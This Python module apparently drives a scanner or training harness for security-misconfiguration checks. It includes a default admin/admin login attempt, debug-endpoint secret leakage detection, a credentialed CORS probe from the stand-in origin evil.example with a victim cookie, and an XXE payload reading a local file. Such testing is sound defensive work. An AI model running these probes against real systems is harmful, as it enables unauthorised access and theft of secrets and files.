"""The A02 checks an attacker (or a scanner) runs, written once for every target.

Author: Animesh Kumar Dubey

Each check takes an httpx-style client and returns ``(succeeded, evidence)``; evidence holds
only stable values (status codes, header names), so it can be recorded as a golden file.
"""

from __future__ import annotations

from pathlib import Path

REQUIRED_HEADERS = ("content-security-policy", "strict-transport-security", "x-content-type-options",
                    "x-frame-options", "referrer-policy")
EVIL = "https://evil.example"


def default_credentials(client, ctx: dict) -> tuple[bool, dict]:
    r = client.post("/admin/login", json={"username": "admin", "password": "admin"})
    return r.status_code == 200 and r.json().get("admin") is True, {"status": r.status_code}


def verbose_errors(client, ctx: dict) -> tuple[bool, dict]:
    """Ask for an order that makes the backend fail; look for internals in the answer."""
    r = client.get("/api/orders/7")
    leaked = [m for m in ("Traceback", "postgresql://", "ConnectionError", ".py") if m in r.text]
    return bool(leaked), {"status": r.status_code, "leaked": leaked}


def debug_endpoints(client, ctx: dict) -> tuple[bool, dict]:
    paths = ctx.get("debug_paths", ("/debug/env", "/docs", "/openapi.json"))
    statuses = {p: client.get(p).status_code for p in paths}
    leak = client.get(paths[0])
    secret_out = ctx["payment_key"] in leak.text
    return secret_out or any(s == 200 for s in statuses.values()), {"statuses": statuses, "secret_in_body": secret_out}


def permissive_cors(client, ctx: dict) -> tuple[bool, dict]:
    """A credentialed request from a foreign origin: is that origin allowed to read the answer?"""
    r = client.get("/api/orders/1", headers={"Origin": EVIL, "Cookie": "session=victim"})
    pre = client.options("/api/orders/1", headers={"Origin": EVIL, "Access-Control-Request-Method": "GET"})
    allowed = r.headers.get("access-control-allow-origin") == EVIL and \
        r.headers.get("access-control-allow-credentials") == "true"
    return allowed, {"allow_origin": r.headers.get("access-control-allow-origin"),
                     "allow_credentials": r.headers.get("access-control-allow-credentials"),
                     "preflight_status": pre.status_code}


def missing_headers(client, ctx: dict) -> tuple[bool, dict]:
    r = client.get("/")
    missing = [h for h in REQUIRED_HEADERS if h not in r.headers]
    return bool(missing), {"missing": missing}


def xxe(client, ctx: dict) -> tuple[bool, dict]:
    """An order import whose DTD defines an entity that reads a local file."""
    secret: Path = ctx["secret_file"]
    body = (f'<?xml version="1.0"?><!DOCTYPE order [<!ENTITY leak SYSTEM "file://{secret}">]>'
            '<order><item>&leak;</item></order>')
    r = client.post("/api/orders/import", content=body, headers={"Content-Type": "application/xml"})
    leaked = r.status_code == 200 and any("dev-only-not-a-secret" in i for i in r.json().get("items", []))
    return leaked, {"status": r.status_code}


ALL = {"default_credentials": default_credentials, "verbose_errors": verbose_errors,
       "debug_endpoints": debug_endpoints, "permissive_cors": permissive_cors,
       "missing_headers": missing_headers, "xxe": xxe}


def run_all(client, ctx: dict) -> dict:
    results = {}
    for name, check in ALL.items():
        ok, evidence = check(client, ctx)
        results[name] = {"succeeded": ok, **evidence}
    return results
